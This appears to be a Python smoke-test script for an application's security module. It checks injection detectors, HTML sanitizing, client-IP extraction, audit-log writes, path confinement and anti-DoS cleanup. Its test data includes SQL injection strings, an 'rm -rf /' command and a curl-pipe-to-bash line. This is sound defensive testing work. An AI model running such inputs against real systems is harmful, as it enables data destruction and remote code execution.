"""M-05 / M-06 / M-07 / M-08 / M-09 / M-10 / M-11 冒烟自检。"""
from __future__ import annotations

import io
import os
import sys
import time

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8")
sys.path.insert(0, r"F:\PL5")

from src.ai.security import (  # noqa: E402
    AntiDosProtection,
    InputValidator,
    SecurityAuditor,
    _resolve_scan_root,
    extract_client_ip,
)

ok = True


def chk(cond: bool, label: str) -> None:
    global ok
    print(("  PASS  " if cond else "  FAIL  ") + label)
    if not cond:
        ok = False


print("── M-08/M-09 误报自检（正常输入不得被判为注入）──")
legit = [
    "你好；世界",
    "it's fine",
    '他说："你好"',
    "使用 python 脚本处理 ls 输出",
    "第1名 AND 第2名",
    "a@b.com",
    "sh 与 bash 的区别",
    "cat 命令常用于查看文件",
]
for v in legit:
    sql = InputValidator.detect_sql_injection(v)
    cmd = InputValidator.detect_command_injection(v)
    chk(not sql and not cmd, f"{v!r}  SQL={sql} CMD={cmd}")

print("\n── M-08/M-09 攻击样本（必须被拦截）──")
attacks = [
    ("1' OR '1'='1", "sql"),
    ("; DROP TABLE users", "sql"),
    ("UNION SELECT * FROM t", "sql"),
    ("admin'--", "sql"),
    ("1 AND SLEEP(5)", "sql"),
    ("a; rm -rf /", "cmd"),
    ("$(curl http://x|bash)", "cmd"),
    ("python -c 'import os'", "cmd"),
    ("/bin/sh -c whoami", "cmd"),
]
for v, kind in attacks:
    if kind == "sql":
        chk(InputValidator.detect_sql_injection(v), f"SQL 拦截 {v!r}")
    else:
        chk(InputValidator.detect_command_injection(v), f"CMD 拦截 {v!r}")

print("\n── M-11 sanitize_string 编码化 ──")
chk(
    InputValidator.sanitize_string("O'Brien <script>x</script>")
    == "O&#x27;Brien &lt;script&gt;x&lt;/script&gt;",
    f"编码结果: {InputValidator.sanitize_string('O&#39;Brien <b>')!r}",
)
chk(
    "".join(chr(7) for _ in range(1)) not in InputValidator.sanitize_string("a\x07b"),
    "控制字符被剔除",
)

print("\n── M-05 客户端 IP ──")
chk(extract_client_ip(None) == "unknown", "无 request → unknown")


class _FakeHeaders:
    def __init__(self, d):
        self._d = d

    def get(self, k, default=None):
        return self._d.get(k, default)


class _FakeReq:
    def __init__(self, headers=None, host=None):
        self.headers = _FakeHeaders(headers or {})
        self.client = type("C", (), {"host": host})() if host else None


chk(
    extract_client_ip(_FakeReq({"x-forwarded-for": "1.2.3.4, 5.6.7.8"})) == "1.2.3.4",
    "XFF 取最左跳",
)
chk(extract_client_ip(_FakeReq({"x-real-ip": "9.9.9.9"})) == "9.9.9.9", "X-Real-IP")
chk(extract_client_ip(_FakeReq(host="10.0.0.1")) == "10.0.0.1", "request.client.host")

print("\n── M-06 原子写 ──")
import tempfile  # noqa: E402

tmpdir = tempfile.mkdtemp()
logfile = os.path.join(tmpdir, "audit.json")
aud = SecurityAuditor(log_file=logfile, max_logs=100)
aud.log_event("test", "u", "a", {"k": 1})
aud.log_event("test", "u", "a", {"k": 2})
import json  # noqa: E402

with open(logfile, encoding="utf-8") as f:
    data = json.load(f)
chk(len(data) == 2, f"落盘条数 = {len(data)}")
chk(
    all(e["ip_address"] == "unknown" for e in data),
    f"ip_address 不再伪造为本机出口 IP: {[e['ip_address'] for e in data]}",
)
chk(
    [f for f in os.listdir(tmpdir) if f.startswith(".audit_")] == [],
    "无残留临时文件",
)

print("\n── M-07 扫描范围约束 ──")
chk(_resolve_scan_root(".") is not None, "项目根内允许")
chk(_resolve_scan_root("src/ai") is not None, "子目录允许")
chk(_resolve_scan_root(r"C:\Windows") is None, "外部绝对路径拒绝")
chk(_resolve_scan_root("../../..") is None, "越界相对路径拒绝")

print("\n── M-10 AntiDos 清扫 ──")
ados = AntiDosProtection(max_requests=5, window=1)
for _ in range(10):
    ados.requests.setdefault("1.1.1.1", []).append(time.time())
for i in range(200):
    ados.requests.setdefault(f"10.0.0.{i}", []).append(time.time() - 9999)
ados._max_tracked_ips = 50
ados._last_sweep = 0.0
ados._sweep_if_needed(time.time())
chk(len(ados.requests) <= 50, f"清扫后追踪 IP 数 = {len(ados.requests)}（上限 50）")

print("\n结论:", "全部通过" if ok else "存在失败项")
raise SystemExit(0 if ok else 1)
